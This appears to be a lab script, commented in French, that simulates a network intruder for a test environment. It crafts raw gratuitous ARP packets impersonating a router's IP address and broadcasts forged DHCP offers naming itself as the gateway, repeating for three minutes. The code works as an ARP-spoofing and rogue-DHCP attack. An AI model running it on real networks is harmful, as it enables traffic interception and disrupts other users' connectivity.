"""Intrus de démonstration (labo uniquement, lancé à la demande : make lab-intrus).

Pendant 3 minutes, toutes les 10 secondes :
- ARP gratuit : prétend que l'adresse de routeur-core (10.99.0.11) est la sienne (usurpation) ;
- offre DHCP en diffusion : se présente comme serveur DHCP et passerelle (serveur pirate).
Il n'envoie rien d'autre et ne vise que le réseau isolé du labo.
"""
import ipaddress
import socket
import struct
import time

VICTIM = "10.99.0.11"
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
s.bind(("eth0", 0))
mac = s.getsockname()[4]
me = socket.gethostbyname(socket.gethostname())
ip_b = lambda a: ipaddress.IPv4Address(a).packed


def gratuitous_arp() -> bytes:
    return (b"\xff" * 6 + mac + b"\x08\x06" + struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2) + mac + ip_b(VICTIM) +
            b"\xff" * 6 + ip_b(VICTIM))


def dhcp_offer() -> bytes:
    bootp = bytes([2, 1, 6, 0]) + b"\x12\x34\x56\x78" + b"\x00" * 8 + ip_b("10.99.0.150") + ip_b(me) + b"\x00" * 4
    bootp += b"\x02\x00\x00\x00\x00\x01" + b"\x00" * 10 + b"\x00" * 192 + b"\x63\x82\x53\x63"
    bootp += bytes([53, 1, 2, 54, 4]) + ip_b(me) + bytes([3, 4]) + ip_b(me) + bytes([1, 4]) + ip_b("255.255.255.0") + b"\xff"
    udp = struct.pack("!HHHH", 67, 68, 8 + len(bootp), 0) + bootp
    hdr = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(udp), 0, 0, 64, 17, 0, ip_b(me), ip_b("10.99.0.255"))   # diffusion du sous-réseau (Docker filtre 255.255.255.255)
    csum = sum(struct.unpack("!10H", hdr))
    csum = ~((csum & 0xFFFF) + (csum >> 16)) & 0xFFFF
    hdr = hdr[:10] + struct.pack("!H", csum) + hdr[12:]
    return b"\xff" * 6 + mac + b"\x08\x00" + hdr + udp


print(f"Intrus {me} ({mac.hex(':')}) : usurpation de {VICTIM} et faux serveur DHCP pendant 3 minutes", flush=True)
end = time.time() + 180
while time.time() < end:
    s.send(gratuitous_arp())
    s.send(dhcp_offer())
    time.sleep(10)
print("Fin de l'attaque simulée.", flush=True)
while True:
    time.sleep(3600)
